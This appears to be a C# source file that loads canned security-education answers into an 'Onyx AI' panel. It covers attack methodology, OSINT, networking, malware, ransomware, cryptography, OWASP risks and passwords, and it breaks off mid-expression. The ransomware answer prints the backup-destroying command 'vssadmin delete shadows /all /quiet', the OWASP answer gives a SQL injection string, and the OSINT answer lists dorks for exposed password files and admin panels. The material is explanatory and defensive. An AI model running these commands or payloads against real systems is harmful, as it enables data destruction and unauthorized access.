using System.Collections.Generic;

namespace SecureLockApp
{
    /// <summary>
    /// Onyx AI — DEEP Security Training Module
    /// Covers: hacking techniques, network security, malware, forensics,
    /// encryption deep dives, social engineering, mobile/IoT, incident response.
    /// </summary>
    public static class OnyxTrainingSecurityAdvanced
    {
        public static void Load(AIEducatorPanel ai)
        {
            // ════════════════════════════════════════════════════════════════
            // ── SECTION 1: HOW HACKERS THINK — ATTACK METHODOLOGY ────────────
            // ════════════════════════════════════════════════════════════════

            ai.TrainAI("how do hackers hack how do cyber attacks work methodology",
                "Understanding how attackers think is the foundation of defense.\n\n" +
                "THE CYBER KILL CHAIN (Lockheed Martin Framework):\n" +
                "1. Reconnaissance: Gathering information about the target.\n" +
                "   • Passive: OSINT, LinkedIn, Shodan, DNS records, WHOIS.\n" +
                "   • Active: Port scanning, service fingerprinting.\n\n" +
                "2. Weaponization: Creating the attack payload.\n" +
                "   • Pairing an exploit with a backdoor/RAT.\n" +
                "   • Crafting a malicious document or payload.\n\n" +
                "3. Delivery: Getting the weapon to the target.\n" +
                "   • Phishing email, watering hole, USB drop, malicious ad.\n\n" +
                "4. Exploitation: Triggering the vulnerability.\n" +
                "   • Running code on the victim's machine.\n" +
                "   • Exploiting a software bug, misconfig, or human error.\n\n" +
                "5. Installation: Establishing persistence.\n" +
                "   • Installing backdoor, modifying registry, creating scheduled task.\n\n" +
                "6. Command & Control (C2):\n" +
                "   • Attacker connects to compromised system.\n" +
                "   • Often disguised as normal HTTPS traffic.\n\n" +
                "7. Actions on Objectives:\n" +
                "   • Data exfiltration, ransomware deployment, lateral movement.\n\n" +
                "MITRE ATT&CK FRAMEWORK:\n" +
                "• Industry standard catalog of attacker techniques and tactics.\n" +
                "• 14 tactic categories, hundreds of techniques.\n" +
                "• Used by blue teams to map defenses, red teams to plan attacks.\n" +
                "• Free at attack.mitre.org\n\n" +
                "DEFENSE INSIGHT:\n" +
                "Stopping an attack at step 1-3 is cheapest. At step 7, the damage is done.\n" +
                "This is why detection early in the chain (EDR, email filtering) matters most.");

            ai.TrainAI("types of hackers black hat white hat grey hat ethical hacking",
                "Understanding hacker classifications helps you understand the security ecosystem.\n\n" +
                "BLACK HAT:\n" +
                "• Malicious intent — unauthorized access for personal gain, espionage, disruption.\n" +
                "• Criminal. Activities include ransomware, theft, fraud, espionage.\n\n" +
                "WHITE HAT (Ethical Hackers):\n" +
                "• Security professionals who hack with permission to find and fix vulnerabilities.\n" +
                "• Penetration testers, bug bounty hunters, red team operators.\n" +
                "• Same skills as black hats — different ethics and authorization.\n\n" +
                "GREY HAT:\n" +
                "• Hack without permission but without malicious intent.\n" +
                "• May disclose vulnerabilities publicly without reporting first.\n" +
                "• Still illegal in most jurisdictions — intent doesn't equal legality.\n\n" +
                "NATION-STATE ACTORS (APTs — Advanced Persistent Threats):\n" +
                "• Government-sponsored hacking teams.\n" +
                "• Notable groups:\n" +
                "  - APT29 (Cozy Bear): Russian SVR — SolarWinds attack\n" +
                "  - APT41: Chinese MSS — espionage + financial crime\n" +
                "  - Lazarus Group: North Korea — $3B+ in crypto thefts\n" +
                "  - Sandworm: Russian GRU — power grid attacks, NotPetya\n\n" +
                "HACKTIVISTS:\n" +
                "• Politically/ideologically motivated. Anonymous, LulzSec.\n" +
                "• DDoS campaigns, defacement, data leaks for public exposure.\n\n" +
                "SCRIPT KIDDIES:\n" +
                "• Low-skill users running existing tools/exploits without understanding them.\n" +
                "• Not to be underestimated — they cause real damage with existing tools.\n\n" +
                "INSIDER THREATS:\n" +
                "• Current/former employees, contractors.\n" +
                "• The hardest threat to detect — they already have access.\n" +
                "• Responsible for some of the most damaging breaches in history.");

            ai.TrainAI("what is OSINT open source intelligence gathering",
                "OSINT (Open Source Intelligence) is collecting information from public sources.\n\n" +
                "WHAT IT IS:\n" +
                "• Reconnaissance using only publicly available information.\n" +
                "• Legal in most contexts — the info is already public.\n" +
                "• Used by: hackers, investigators, journalists, researchers, law enforcement.\n\n" +
                "WHAT CAN BE FOUND ABOUT ANYONE:\n" +
                "• Name, employer, location (LinkedIn, company site)\n" +
                "• Email format (hunter.io, clearbit)\n" +
                "• Social media presence — geolocation from photo metadata\n" +
                "• Phone numbers, addresses (data broker sites)\n" +
                "• Relatives and associates\n" +
                "• Breached credentials (haveibeenpwned.com)\n" +
                "• Domain registration info (WHOIS)\n" +
                "• Technologies used by a website (Wappalyzer, Shodan)\n\n" +
                "OSINT TOOLS:\n" +
                "• Maltego: Visual OSINT and link analysis.\n" +
                "• Shodan: Search engine for internet-connected devices.\n" +
                "• theHarvester: Email, domain, IP reconnaissance.\n" +
                "• Recon-ng: Web reconnaissance framework.\n" +
                "• SpiderFoot: Automated OSINT gathering.\n" +
                "• Google Dorks: Specialized Google searches (site:, filetype:, intext:).\n\n" +
                "GOOGLE DORK EXAMPLES:\n" +
                "  site:company.com filetype:pdf — find PDFs on a site\n" +
                "  intitle:'index of' /passwords — find exposed directories\n" +
                "  inurl:admin — find admin panels\n\n" +
                "DEFENDING AGAINST OSINT:\n" +
                "• Minimize public digital footprint.\n" +
                "• Use private domain registration.\n" +
                "• Remove personal info from data broker sites (DeleteMe, Kanary).\n" +
                "• Don't post location data, travel plans, or security-relevant info publicly.\n" +
                "• Use separate email aliases for different purposes.");

            // ════════════════════════════════════════════════════════════════
            // ── SECTION 2: NETWORK SECURITY ─────────────────────────────────
            // ════════════════════════════════════════════════════════════════

            ai.TrainAI("network security fundamentals ports protocols TCP IP",
                "Network security starts with understanding how networks work.\n\n" +
                "THE OSI MODEL (7 Layers):\n" +
                "7. Application — HTTP, HTTPS, DNS, FTP, SMTP\n" +
                "6. Presentation — SSL/TLS, encryption, compression\n" +
                "5. Session — establishes/maintains connections\n" +
                "4. Transport — TCP (reliable), UDP (fast, unreliable) + port numbers\n" +
                "3. Network — IP addresses, routing\n" +
                "2. Data Link — MAC addresses, switches\n" +
                "1. Physical — cables, WiFi signals\n\n" +
                "Attacks happen at every layer. Defense at every layer = defense in depth.\n\n" +
                "CRITICAL PORTS TO KNOW:\n" +
                "• 22 — SSH (secure remote shell)\n" +
                "• 23 — Telnet (INSECURE — never use)\n" +
                "• 25 — SMTP (email sending)\n" +
                "• 53 — DNS (domain name resolution)\n" +
                "• 80 — HTTP (unencrypted web)\n" +
                "• 443 — HTTPS (encrypted web)\n" +
                "• 3389 — RDP (Windows Remote Desktop — massive attack target)\n" +
                "• 445 — SMB (file sharing — target of EternalBlue/WannaCry)\n" +
                "• 3306 — MySQL\n" +
                "• 5432 — PostgreSQL\n\n" +
                "TCP HANDSHAKE (3-way):\n" +
                "SYN → SYN-ACK → ACK\n" +
                "SYN flood attack: Flood with SYN packets, never complete — exhausts server resources.\n\n" +
                "DNS IMPORTANCE:\n" +
                "• DNS = phonebook of the internet (domain → IP address).\n" +
                "• DNS poisoning: Corrupt DNS cache → redirect to malicious site.\n" +
                "• Use encrypted DNS: DNS-over-HTTPS (DoH) or DNS-over-TLS (DoT).\n" +
                "• Good DNS providers: Cloudflare (1.1.1.1), Quad9 (9.9.9.9).\n\n" +
                "FIREWALLS:\n" +
                "• Stateless: Filter by IP/port rules only.\n" +
                "• Stateful: Track connection state — blocks unsolicited inbound traffic.\n" +
                "• NGFW (Next-Gen): Deep packet inspection, application awareness, IDS/IPS.\n" +
                "• Personal: Windows Defender Firewall, pfSense for home.\n" +
                "• Enterprise: Palo Alto, Fortinet, Check Point.");

            ai.TrainAI("VPN how VPN works virtual private network",
                "VPNs create encrypted tunnels for your internet traffic.\n\n" +
                "HOW IT WORKS:\n" +
                "1. Your device encrypts all traffic.\n" +
                "2. Encrypted traffic goes to VPN server.\n" +
                "3. VPN server decrypts and forwards to internet.\n" +
                "4. Websites see VPN server's IP, not yours.\n\n" +
                "WHAT VPNs PROTECT:\n" +
                "✅ Your ISP can't see what sites you visit.\n" +
                "✅ People on the same network (public WiFi) can't intercept traffic.\n" +
                "✅ Websites can't see your real IP address.\n" +
                "✅ Geographic restrictions can be bypassed.\n\n" +
                "WHAT VPNs DON'T PROTECT:\n" +
                "❌ The VPN provider can still see your traffic (you've moved trust, not eliminated it).\n" +
                "❌ Malware already on your device.\n" +
                "❌ Login credentials being stolen via phishing.\n" +
                "❌ Anonymity — if you log into accounts, you're identified.\n\n" +
                "VPN PROTOCOLS:\n" +
                "• WireGuard: Fastest, most modern. Recommended.\n" +
                "• OpenVPN: Battle-tested, slower. Still widely used.\n" +
                "• IKEv2/IPSec: Good for mobile, fast reconnection.\n" +
                "• Avoid: PPTP (broken, 1998 protocol). L2TP alone (unencrypted).\n\n" +
                "CHOOSING A VPN:\n" +
                "• Must have: No-logs policy (audited), strong protocol, no DNS leaks.\n" +
                "• Recommended: Mullvad (accepts cash/crypto, very private), ProtonVPN (Swiss law).\n" +
                "• Avoid: Free VPNs — they monetize YOUR data. The product is you.\n" +
                "• Avoid: VPNs headquartered in 14 Eyes countries without proven no-logs policy.\n\n" +
                "FOR CRYPTO SPECIFICALLY:\n" +
                "• Use VPN to mask that you're conducting crypto transactions.\n" +
                "• Prevents ISP-level surveillance of blockchain activity.\n" +
                "• Don't use the same VPN server you always use — vary if privacy matters.");

            ai.TrainAI("what is a man in the middle attack MITM",
                "A Man-in-the-Middle (MITM) attack intercepts communication between two parties.\n\n" +
                "HOW IT WORKS:\n" +
                "• Alice thinks she's talking to Bob.\n" +
                "• Mallory intercepts and relays messages — reading/modifying everything.\n" +
                "• Neither Alice nor Bob knows Mallory is in the middle.\n\n" +
                "MITM ATTACK TYPES:\n\n" +
                "ARP Poisoning:\n" +
                "• Attacker sends fake ARP replies on local network.\n" +
                "• Associates attacker's MAC address with gateway IP.\n" +
                "• All traffic routes through attacker.\n" +
                "• Works only on local network.\n\n" +
                "DNS Spoofing:\n" +
                "• Corrupt DNS cache → domain resolves to attacker's IP.\n" +
                "• User visits 'bank.com' but lands on attacker's fake bank site.\n\n" +
                "SSL Stripping:\n" +
                "• Downgrade HTTPS connection to HTTP.\n" +
                "• User sees http:// instead of https:// — data sent unencrypted.\n" +
                "• Countered by HSTS (HTTP Strict Transport Security).\n\n" +
                "Evil Twin WiFi:\n" +
                "• Create a fake access point with same SSID as legitimate network.\n" +
                "• Victims connect to attacker's network.\n" +
                "• Attacker intercepts all traffic.\n\n" +
                "BGP Hijacking:\n" +
                "• Nation-state level — reroute entire internet traffic segments.\n" +
                "• Used in attacks against Bitcoin mining pools and crypto exchanges.\n\n" +
                "DEFENSES:\n" +
                "• HTTPS everywhere — TLS encrypts content even if traffic is intercepted.\n" +
                "• Certificate pinning: Apps reject certs not matching expected fingerprint.\n" +
                "• VPN on public WiFi.\n" +
                "• Check for HTTPS padlock + correct domain before entering credentials.\n" +
                "• DNSSEC: Cryptographically signed DNS responses.");

            ai.TrainAI("DDoS attack what is distributed denial of service",
                "A DDoS (Distributed Denial of Service) attack overwhelms a target until it goes down.\n\n" +
                "HOW IT WORKS:\n" +
                "• Attacker commands thousands/millions of compromised devices (botnet).\n" +
                "• All devices simultaneously flood the target with traffic.\n" +
                "• Target's bandwidth, CPU, or connections are exhausted.\n" +
                "• Legitimate users can't get through — service is denied.\n\n" +
                "DDOS TYPES:\n\n" +
                "Volumetric Attacks:\n" +
                "• Flood bandwidth with massive traffic volume.\n" +
                "• Measured in Gbps. Record attacks: 3.47 Tbps (Azure, 2021).\n" +
                "• UDP floods, ICMP floods, DNS amplification.\n\n" +
                "Protocol Attacks:\n" +
                "• Exploit protocol weaknesses to exhaust state tables.\n" +
                "• SYN floods: Half-open TCP connections exhaust connection table.\n" +
                "• Measured in packets per second (pps).\n\n" +
                "Application Layer (L7) Attacks:\n" +
                "• Mimic legitimate requests — harder to detect.\n" +
                "• HTTP floods: Thousands of requests to expensive endpoints.\n" +
                "• Slowloris: Keep connections open with slow requests — exhausts thread pool.\n\n" +
                "AMPLIFICATION ATTACKS:\n" +
                "• Use protocols that reply with more data than requested.\n" +
                "• DNS amplification: 60-70x amplification factor.\n" +
                "• NTP amplification: Up to 556x amplification.\n" +
                "• Attacker spoofs victim's IP as source — replies flood victim.\n\n" +
                "DEFENSES:\n" +
                "• Cloudflare / Akamai / AWS Shield for DDoS protection.\n" +
                "• Rate limiting on API endpoints.\n" +
                "• Anycast routing — distribute attack traffic globally.\n" +
                "• BGP blackholing — null-route attacker IPs upstream.\n" +
                "• CAPTCHAs for L7 attacks.\n\n" +
                "RELEVANCE TO CRYPTO:\n" +
                "• Exchanges are frequent DDoS targets during high-volume trading.\n" +
                "• DDoS during market volatility prevents users from trading/withdrawing.\n" +
                "• Some attackers DDoS exchanges to suppress information during market manipulation.");

            // ════════════════════════════════════════════════════════════════
            // ── SECTION 3: MALWARE — EVERY TYPE ─────────────────────────────
            // ════════════════════════════════════════════════════════════════

            ai.TrainAI("types of malware viruses trojans ransomware explained",
                "Malware (malicious software) covers every type of program designed to harm.\n\n" +
                "VIRUS:\n" +
                "• Self-replicating code that attaches to legitimate files.\n" +
                "• Spreads when the infected file is executed or shared.\n" +
                "• Classic type — less common now vs other malware.\n\n" +
                "WORM:\n" +
                "• Self-replicates across networks WITHOUT needing a host file.\n" +
                "• WannaCry (2017): Spread via EternalBlue (NSA exploit), infected 200,000+ systems.\n" +
                "• ILOVEYOU (2000): Email worm, $10B+ damage.\n\n" +
                "TROJAN:\n" +
                "• Disguised as legitimate software — 'Trojan horse.'\n" +
                "• Doesn't self-replicate — user must run it.\n" +
                "• Often installs backdoors, RATs, or credential stealers.\n\n" +
                "RANSOMWARE:\n" +
                "• Encrypts victim's files, demands payment for decryption key.\n" +
                "• Double extortion: Also threatens to publish stolen data.\n" +
                "• Triple extortion: Also DDoS the victim.\n" +
                "• Top groups: LockBit, BlackCat (ALPHV), Clop, Royal.\n" +
                "• Average ransom demand: $1.5M+ (enterprise). Colonial Pipeline: $4.4M.\n" +
                "• Prevention: Backups (offline, tested), patching, EDR, email filtering.\n\n" +
                "SPYWARE:\n" +
                "• Covertly monitors activity — keystrokes, screenshots, camera.\n" +
                "• Pegasus (NSO Group): Nation-state spyware targeting journalists, activists.\n" +
                "• Deployed via zero-click exploits — no user interaction needed.\n\n" +
                "KEYLOGGER:\n" +
                "• Records every keystroke — captures passwords, private keys, messages.\n" +
                "• Hardware: Plugged between keyboard and computer.\n" +
                "• Software: Runs invisibly in background.\n\n" +
                "RAT (Remote Access Trojan):\n" +
                "• Gives attacker full remote control of victim's machine.\n" +
                "• Can activate webcam, mic, exfiltrate files, log keystrokes.\n" +
                "• Common RATs: njRAT, AsyncRAT, DarkComet.\n\n" +
                "ROOTKIT:\n" +
                "• Hides itself and other malware from the OS and security tools.\n" +
                "• Lives in kernel space — hardest to detect and remove.\n" +
                "• May require full OS reinstall to clean.\n\n" +
                "BOTNET:\n" +
                "• Network of compromised machines ('bots') controlled remotely.\n" +
                "• Used for: DDoS, spam, crypto mining, credential stuffing.\n" +
                "• Largest: Emotet (millions of machines before 2021 takedown).\n\n" +
                "CRYPTOJACKER:\n" +
                "• Hijacks device resources to mine cryptocurrency for attacker.\n" +
                "• Often runs in browser via JavaScript, or installed via malware.\n" +
                "• Signs: High CPU usage, slow performance, overheating.\n" +
                "• Check Task Manager — unknown processes at 100% CPU.");

            ai.TrainAI("how does ransomware work prevention recovery",
                "Ransomware is the most damaging malware type targeting businesses and individuals.\n\n" +
                "HOW IT WORKS — STEP BY STEP:\n" +
                "1. Initial Access: Phishing email, RDP brute force, or software vulnerability.\n" +
                "2. Persistence: Malware installs itself to survive reboots.\n" +
                "3. Privilege Escalation: Gain admin/system rights.\n" +
                "4. Lateral Movement: Spread to other machines on the network.\n" +
                "5. Data Exfiltration: Steal data BEFORE encrypting (for double extortion).\n" +
                "6. Shadow Copy Deletion: Delete Windows backups to prevent easy recovery.\n" +
                "   Command: vssadmin delete shadows /all /quiet\n" +
                "7. Encryption: Each file encrypted with unique key. Keys encrypted with attacker's public key.\n" +
                "8. Ransom Note: Displays payment instructions, timer, and support contact.\n\n" +
                "ENCRYPTION USED BY RANSOMWARE:\n" +
                "• AES-256 for file encryption (fast, symmetric).\n" +
                "• RSA-2048 or higher to encrypt the AES key (only attacker has private key).\n" +
                "• Mathematically unbreakable without the decryptor. Paying is often the only option.\n\n" +
                "PREVENTION:\n" +
                "• Offline backups — 3-2-1 rule: 3 copies, 2 media types, 1 offsite.\n" +
                "• Test backups — a backup you haven't verified is not a backup.\n" +
                "• Disable RDP or put behind VPN — don't expose port 3389 to internet.\n" +
                "• Email filtering — intercept malicious attachments/links.\n" +
                "• EDR (Endpoint Detection & Response) — detect ransomware behavior patterns.\n" +
                "• Patch operating systems and software.\n" +
                "• Principle of least privilege — users have only necessary access.\n" +
                "• Network segmentation — contain spread if one machine is hit.\n\n" +
                "IF INFECTED:\n" +
                "1. ISOLATE immediately — unplug network cables, disable WiFi.\n" +
                "2. Do NOT restart — may destroy forensic evidence or trigger failsafe.\n" +
                "3. Report to law enforcement (FBI IC3, CISA in US).\n" +
                "4. Check nomoreransom.org — free decryptors exist for some families.\n" +
                "5. Contact incident response firm — decision to pay requires expert guidance.\n\n" +
                "TO PAY OR NOT:\n" +
                "• No guarantee of decryptor delivery.\n" +
                "• Funds ransomware operations.\n" +
                "• Some ransomware groups are sanctioned — paying may be illegal.\n" +
                "• Best answer: never reach this point. Backups eliminate the leverage.");

            // ════════════════════════════════════════════════════════════════
            // ── SECTION 4: ENCRYPTION DEEP DIVE ─────────────────────────────
            // ════════════════════════════════════════════════════════════════

            ai.TrainAI("how does AES encryption work AES 256 symmetric encryption",
                "AES (Advanced Encryption Standard) is the gold standard of symmetric encryption.\n\n" +
                "HISTORY:\n" +
                "• NIST competition 1997–2001 to replace DES.\n" +
                "• Winner: Rijndael algorithm by Joan Daemen and Vincent Rijmen.\n" +
                "• Adopted as AES in 2001. Still unbroken.\n\n" +
                "KEY SIZES:\n" +
                "• AES-128: 128-bit key — 3.4 × 10³⁸ possible keys.\n" +
                "• AES-192: 192-bit key.\n" +
                "• AES-256: 256-bit key — 1.16 × 10⁷⁷ possible keys.\n" +
                "• All are considered secure. AES-256 is most future-proof (quantum considerations).\n\n" +
                "HOW AES WORKS (internals):\n" +
                "• Operates on 4×4 blocks of bytes (128 bits at a time).\n" +
                "• AES-128: 10 rounds. AES-192: 12 rounds. AES-256: 14 rounds.\n" +
                "• Each round performs 4 operations:\n" +
                "  1. SubBytes: Each byte substituted via S-box (non-linearity).\n" +
                "  2. ShiftRows: Rows cyclically shifted left.\n" +
                "  3. MixColumns: Matrix multiplication over Galois Field (diffusion).\n" +
                "  4. AddRoundKey: XOR with round key derived from main key.\n\n" +
                "MODES OF OPERATION:\n" +
                "• ECB (Electronic Codebook): NEVER USE. Same input → same output. Patterns visible.\n" +
                "• CBC (Cipher Block Chaining): XOR with previous ciphertext block. Needs IV.\n" +
                "• CTR (Counter): Converts AES to stream cipher. Parallelizable.\n" +
                "• GCM (Galois/Counter Mode): CTR + authentication tag. Provides AEAD.\n" +
                "  → GCM is the recommended mode for modern applications.\n\n" +
                "IV (Initialization Vector):\n" +
                "• Random value ensuring same plaintext → different ciphertext each time.\n" +
                "• Does NOT need to be secret. Must be unique (never reuse IV with same key).\n" +
                "• IV reuse with CTR/GCM is catastrophic — can reveal plaintext.\n\n" +
                "ONYXLOCK CONNECTION:\n" +
                "OnyxLock uses AES-256-CBC with a unique randomly generated IV per encryption.\n" +
                "The format stored is: [Salt (16 bytes)][IV (16 bytes)][Ciphertext].\n" +
                "This is a secure, standard implementation.");

            ai.TrainAI("how does RSA encryption work public key cryptography asymmetric",
                "RSA is the most widely used asymmetric (public-key) encryption algorithm.\n\n" +
                "THE CONCEPT:\n" +
                "• Asymmetric: Two different but mathematically related keys.\n" +
                "• Public key: Shared openly. Used to ENCRYPT or VERIFY.\n" +
                "• Private key: Kept secret. Used to DECRYPT or SIGN.\n" +
                "• What one key does, only the other can undo.\n\n" +
                "RSA MATHEMATICS (simplified):\n" +
                "1. Choose two large primes p and q.\n" +
                "2. n = p × q (the modulus — public).\n" +
                "3. φ(n) = (p-1)(q-1) — Euler's totient.\n" +
                "4. Choose e (public exponent, usually 65537).\n" +
                "5. d = modular inverse of e mod φ(n) — the private key.\n\n" +
                "Encryption: ciphertext = plaintext^e mod n\n" +
                "Decryption: plaintext = ciphertext^d mod n\n\n" +
                "SECURITY BASIS:\n" +
                "• Security relies on the difficulty of factoring large numbers.\n" +
                "• Easy: Multiply two 2048-bit primes. Milliseconds.\n" +
                "• Hard: Factor their product back into the two primes. Computationally infeasible.\n" +
                "• RSA-2048: No classical computer can factor within billions of years.\n" +
                "• Quantum threat: Shor's algorithm could factor RSA keys. Not yet practical.\n\n" +
                "KEY SIZES:\n" +
                "• 1024-bit: Deprecated. Weak.\n" +
                "• 2048-bit: Minimum recommended. Industry standard.\n" +
                "• 4096-bit: High security. Slower operations.\n\n" +
                "REAL-WORLD USES:\n" +
                "• TLS/HTTPS: Key exchange during connection setup.\n" +
                "• SSH: Authentication to servers.\n" +
                "• Email signing (S/MIME, PGP).\n" +
                "• Code signing certificates.\n" +
                "• Bitcoin/Ethereum use ECDSA (elliptic curve), not RSA — much smaller keys.");

            ai.TrainAI("hashing explained SHA256 MD5 bcrypt password hashing",
                "Cryptographic hashing converts any input into a fixed-length output — and it's one-way.\n\n" +
                "PROPERTIES OF SECURE HASHES:\n" +
                "• Deterministic: Same input always = same output.\n" +
                "• One-way: Cannot reverse the hash to get input.\n" +
                "• Avalanche effect: 1-bit change in input = completely different output.\n" +
                "• Collision resistant: Infeasible to find two inputs with same hash.\n" +
                "• Fixed length: Output length is always the same (regardless of input size).\n\n" +
                "HASH ALGORITHMS:\n\n" +
                "MD5 (128-bit):\n" +
                "• BROKEN. Collision attacks proven. Do NOT use for security.\n" +
                "• Still used for file integrity checks (not security) — checksums.\n\n" +
                "SHA-1 (160-bit):\n" +
                "• BROKEN. Google's SHAttered attack found collision in 2017.\n" +
                "• Deprecated in TLS certificates.\n\n" +
                "SHA-256 / SHA-512 (SHA-2 family):\n" +
                "• Industry standard. Bitcoin uses SHA-256 for everything.\n" +
                "• SHA-256 output: 64 hex characters (256 bits).\n" +
                "• Still secure — no practical collisions found.\n\n" +
                "SHA-3 / Keccak:\n" +
                "• Different internal design (sponge construction) from SHA-2.\n" +
                "• Ethereum uses Keccak-256 for addresses and transactions.\n\n" +
                "PASSWORD HASHING (special case):\n" +
                "Regular hashes are fast — bad for passwords (attackers can hash billions/second).\n\n" +
                "• bcrypt: Deliberately slow. Work factor adjustable. Has built-in salt.\n" +
                "• Argon2: Won 2015 Password Hashing Competition. Best current standard.\n" +
                "  Memory-hard — resists GPU/ASIC attacks.\n" +
                "• PBKDF2: Iterates hash function 100,000+ times. NIST-approved.\n" +
                "• scrypt: Memory-hard. Used by Litecoin.\n\n" +
                "SALTING:\n" +
                "• Random data added to password before hashing.\n" +
                "• Prevents rainbow table attacks.\n" +
                "• Makes duplicate passwords produce different hashes.\n" +
                "• Must be unique per password.\n\n" +
                "ONYXLOCK CONNECTION:\n" +
                "OnyxLock uses PBKDF2 with 100,000 iterations, a unique random salt per user,\n" +
                "to derive the AES key from the user's password. This makes brute force\n" +
                "100,000x harder than a direct SHA-256 hash.");

            ai.TrainAI("what is TLS SSL HTTPS how secure connections work certificates",
                "TLS (Transport Layer Security) is the protocol securing most internet communication.\n\n" +
                "WHAT IT PROVIDES:\n" +
                "• Confidentiality: Traffic is encrypted — can't be read in transit.\n" +
                "• Integrity: Data can't be modified without detection.\n" +
                "• Authentication: Proves the server is who it claims to be.\n\n" +
                "TLS HANDSHAKE (TLS 1.3 simplified):\n" +
                "1. Client Hello: Sends supported cipher suites, TLS version, random bytes.\n" +
                "2. Server Hello: Chooses cipher suite, sends certificate.\n" +
                "3. Certificate Verification: Client verifies cert is signed by trusted CA.\n" +
                "4. Key Exchange: Using ECDHE (Elliptic Curve Diffie-Hellman Ephemeral).\n" +
                "5. Session Keys Derived: Both sides derive symmetric keys.\n" +
                "6. Encrypted Communication Begins.\n\n" +
                "CERTIFICATE AUTHORITY (CA):\n" +
                "• Trusted third parties that sign TLS certificates.\n" +
                "• Root CAs: Built into OS/browser (DigiCert, Let's Encrypt, Comodo).\n" +
                "• Domain Validation (DV): Only proves domain ownership. Phishing sites can have DV certs.\n" +
                "• Extended Validation (EV): Manual company verification — higher trust.\n" +
                "• Certificate Transparency: Public log of all certs issued — prevents fake certs.\n\n" +
                "FORWARD SECRECY:\n" +
                "• TLS 1.3 mandates ephemeral key exchange (ECDHE).\n" +
                "• Even if server's private key is later compromised, past sessions can't be decrypted.\n" +
                "• TLS 1.2 without ECDHE: Compromise future key = decrypt ALL past sessions.\n\n" +
                "COMMON ATTACKS:\n" +
                "• BEAST, POODLE, DROWN: Attacks on old TLS/SSL versions.\n" +
                "• Heartbleed: OpenSSL memory leak exposed private keys (2014).\n" +
                "• CRIME/BREACH: Compression oracle attacks against TLS.\n\n" +
                "BEST PRACTICES:\n" +
                "• TLS 1.3 only (disable 1.0 and 1.1 — deprecated).\n" +
                "• Strong cipher suites only (avoid RC4, 3DES).\n" +
                "• HSTS (HTTP Strict Transport Security): Force HTTPS always.\n" +
                "• Certificate pinning for sensitive applications.\n" +
                "• Renew certificates before expiry (Let's Encrypt automates this).");

            // ════════════════════════════════════════════════════════════════
            // ── SECTION 5: WEB SECURITY ──────────────────────────────────────
            // ════════════════════════════════════════════════════════════════

            ai.TrainAI("OWASP top 10 web vulnerabilities SQL injection XSS",
                "The OWASP Top 10 are the most critical web application security risks.\n\n" +
                "1. BROKEN ACCESS CONTROL:\n" +
                "• Users accessing resources they shouldn't (other users' data, admin functions).\n" +
                "• Example: Changing URL from /user/123 to /user/124 to see another account.\n" +
                "• Fix: Server-side authorization checks on every request.\n\n" +
                "2. CRYPTOGRAPHIC FAILURES:\n" +
                "• Sensitive data unencrypted, weak algorithms, hardcoded keys.\n" +
                "• Fix: Encrypt sensitive data, use TLS, no MD5/SHA-1 for security.\n\n" +
                "3. INJECTION (SQL INJECTION):\n" +
                "• User input inserted directly into SQL query without sanitization.\n" +
                "• Classic example:\n" +
                "  Input: ' OR '1'='1\n" +
                "  Query becomes: SELECT * FROM users WHERE password='' OR '1'='1'\n" +
                "  Result: Logs in without knowing password. Can dump entire database.\n" +
                "• Fix: Parameterized queries / prepared statements. Input validation.\n\n" +
                "4. INSECURE DESIGN:\n" +
                "• Architectural flaws — security wasn't designed in from the start.\n\n" +
                "5. SECURITY MISCONFIGURATION:\n" +
                "• Default passwords, unnecessary services, verbose error messages.\n" +
                "• Example: Default admin/admin credentials on a router.\n\n" +
                "6. VULNERABLE COMPONENTS:\n" +
                "• Outdated libraries with known vulnerabilities (Log4Shell — log4j CVE).\n" +
                "• Fix: Software composition analysis, automated patching.\n\n" +
                "7. AUTHENTICATION FAILURES:\n" +
                "• Weak passwords allowed, no MFA, broken session management.\n\n" +
                "8. CROSS-SITE SCRIPTING (XSS):\n" +
                "• Attacker injects malicious JavaScript into a page served to others.\n" +
                "• Reflected: Payload in URL parameter, executes in victim's browser.\n" +
                "• Stored: Payload saved in database, executes for all viewers.\n" +
                "• DOM-based: Payload executed by JavaScript directly.\n" +
                "• Fix: Output encoding, Content Security Policy (CSP).\n\n" +
                "9. INSECURE DESERIALIZATION:\n" +
                "• Malicious data in serialized objects leads to RCE.\n\n" +
                "10. INSUFFICIENT LOGGING:\n" +
                "• No logs = no visibility = no breach detection.\n" +
                "• Average breach detection time: 204 days (IBM, 2023).\n\n" +
                "CSRF (Cross-Site Request Forgery) — also critical:\n" +
                "• Tricks user's browser into sending unintended requests.\n" +
                "• Example: Image tag on malicious site triggers bank transfer.\n" +
                "• Fix: CSRF tokens, SameSite cookies.");

            // ════════════════════════════════════════════════════════════════
            // ── SECTION 6: PASSWORD SECURITY ─────────────────────────────────
            // ════════════════════════════════════════════════════════════════

            ai.TrainAI("password security strong password manager best practices",
                "Passwords are the first line of defense for most accounts. Most people get this wrong.\n\n" +
                "PASSWORD STRENGTH REALITY:\n" +
                "• 'Password123!' is weak — meets complexity rules but is easily guessed.\n" +
                "• Length beats complexity: 'correct horse battery staple' is more secure.\n" +
                "• Entropy = randomness. More entropy = stronger password.\n" +
                "• 12+ characters minimum. 16+ for sensitive accounts.\n\n" +
                "ATTACK METHODS:\n" +
                "• Dictionary attack: Try common words and variations.\n" +
                "• Brute force: Try every combination. Feasibility depends on length.\n" +
                "• Credential stuffing: Use leaked username/password pairs from breaches.\n" +
                "• Mask attack: Use known patterns (Month+Year, Capital+Word+Numbers).\n" +
                "• Rule-based: Leetspeak, capitalization variations of dictionary words.\n\n" +
                "CRACKING SPEEDS (offline, modern GPU):\n" +
                "• 8-char password (numbers+letters): Cracked in minutes.\n" +
                "• 12-char random: Centuries without the hash.\n" +
                "• bcrypt slows this 100,000x — that's the point.\n\n" +
                "PASSWORD MANAGER — ESSENTIAL:\n" +
                "• Generate and store unique strong passwords for every site.\n" +
                "• You only need to remember one master password.\n" +
                "• Options:\n" +
                "  - Bitwarden: Open source, free tier, audited. Best recommendation.\n" +
                "  - 1Password: Excellent UX, great team features.\n" +
                "  - KeePassXC: Fully offline, open source. For maximum control.\n" +
                "  - Avoid: LastPass (multiple breaches), any closed-source with bad track record.\n\n" +
                "MULTI-FACTOR AUTHENTICATION (MFA):\n" +
                "• Something you know (password) + something you have or are.\n" +
                "• Types by strength (weakest to strongest):\n" +
                "  1. SMS OTP — weakest. Vulnerable to SIM swap.\n" +
                "  2. Email OTP — better than SMS, still account-based.\n" +
                "  3. TOTP (authenticator app): Google Authenticator, Authy, Aegis.\n" +
                "     Time-based codes. Phishable if user enters code on fake site.\n" +
                "  4. Hardware Key (FIDO2/WebAuthn): YubiKey, Titan Key.\n" +
